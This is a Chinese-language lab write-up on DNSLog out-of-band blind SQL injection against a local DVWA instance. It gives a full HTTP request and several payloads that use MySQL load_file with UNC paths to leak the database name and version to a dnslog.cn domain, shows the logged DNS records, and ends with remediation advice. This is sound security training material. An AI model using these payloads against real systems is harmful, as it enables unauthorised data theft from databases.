# 环境

http://127.0.0.1/dvwa/vulnerabilities/sqli_blind/
Security Level: low（小皮面板部署，Windows 环境，当前库名 pikachu）
DNSLog 平台：http://www.dnslog.cn/

前提条件（缺一不可）：
- MySQL 跑在 **Windows** 上：`load_file` 的 UNC 路径 `\\域名\共享` 只有 Windows 会发起 DNS 解析，Linux 不行；
- `secure_file_priv` 为空（小皮面板默认如此），否则 load_file 被禁；
- 数据库账号有 FILE 权限。

# 请求

GET 提交，payload 放在 id 参数里（盲注页面）：

```http
GET /dvwa/vulnerabilities/sqli_blind/?id=1%27+and+load_file(concat(%27//%27,database(),%27.eb0k3w.dnslog.cn/123%27))%23&Submit=Submit HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=low
```

- 只需把单引号编码成 `%27`，`/`、`.` 在 query 里可以原样写。
- 页面本身仍然只有 exists / MISSING 两种响应，数据不走页面，走 **DNS 带外**回传。
- 末尾的 `/123` 是随便拼的路径占位，纯粹是为了满足 UNC 路径的语法要求。

# Payload
```
1' and load_file(concat('//',数据库语句,'.dnslog地址/abc'))#
1' and load_file(concat('//',(select database()),'.eb0k3w.dnslog.cn/abc'))#
#→ concat 把库名拼进域名，MySQL 解析 \\pikachu.eb0k3w.dnslog.cn\abc 前先做 DNS 查询，库名随 DNS 带出
1' and load_file(concat('//',(select version()),'.npg6y9.dnslog.cn/abc'))#
#→ 同理把 version() 拼进域名，DNSLog 平台记录到 8.0.12.npg6y9.dnslog.cn，版本号带出
```

# 关键响应
```
页面：true : User ID exists in the database.      （页面照旧只回显盲注两种状态）

DNSLog 平台点"刷新记录"，DNS 查询记录里出现：
pikachu.eb0k3w.dnslog.cn          # 库名 pikachu
8.0.12.npg6y9.dnslog.cn           # 版本 8.0.12
```

# 总结

- DNSlog 注入属于**带外注入（OOB）**：数据不通过页面回显，而是被拼进域名，借 MySQL 发起的 DNS 解析"外传"到攻击者控制的平台。
- 相比布尔盲注逐位问，DNSlog 一次请求就能带走**一整段**数据（库名、版本号等），效率高、流量小、更隐蔽。
- 前面总结过它是"看似安全的场景下获取敏感信息"——实际前提相当苛刻（Windows + secure_file_priv 为空 + FILE 权限），三个条件在正经生产环境很难同时满足。

# 修复建议

1. **参数化查询（根本修复）**：不要拼接 SQL，用预编译占位，id 按整数绑定。
2. **输入校验**：id 只允许整数，非整数直接拒绝。
3. **限制出站 DNS 查询**：数据库服务器只允许向指定 DNS 服务器发起解析，阻断到外网域名的查询，带外通道自然失效。
4. **收紧 load_file 前提**：设置 `secure_file_priv` 指向固定目录（或 NULL），收回数据库账号的 FILE 权限，从源头禁掉 UNC 读取。
5. **系统禁用不必要的 DNS 功能 / 网络隔离**：数据库主机不放公网、不出网，即使有注入也没有外传通道。